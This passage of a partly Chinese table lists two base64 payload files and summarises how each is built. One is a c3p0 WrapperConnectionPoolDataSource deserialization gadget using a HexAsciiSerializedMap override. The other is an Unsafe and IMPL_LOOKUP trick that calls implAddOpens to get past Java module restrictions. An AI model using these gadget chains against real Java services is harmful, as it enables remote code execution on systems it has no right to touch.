| `p_random_gadget.b64` | 2233 B | c3p0 `WrapperConnectionPoolDataSource`，`userOverridesAsString = "HexAsciiSerializedMap:" + hex(ser({word: c3p0#PoolBackedDataSource})) + ";"` |
| `p_rgate.b64` | 4221 B | `Carrier` + 默认包类 `K`（`Unsafe` 取 `IMPL_LOOKUP` → `implAddOpens` 开 `jdk.internal.access`） |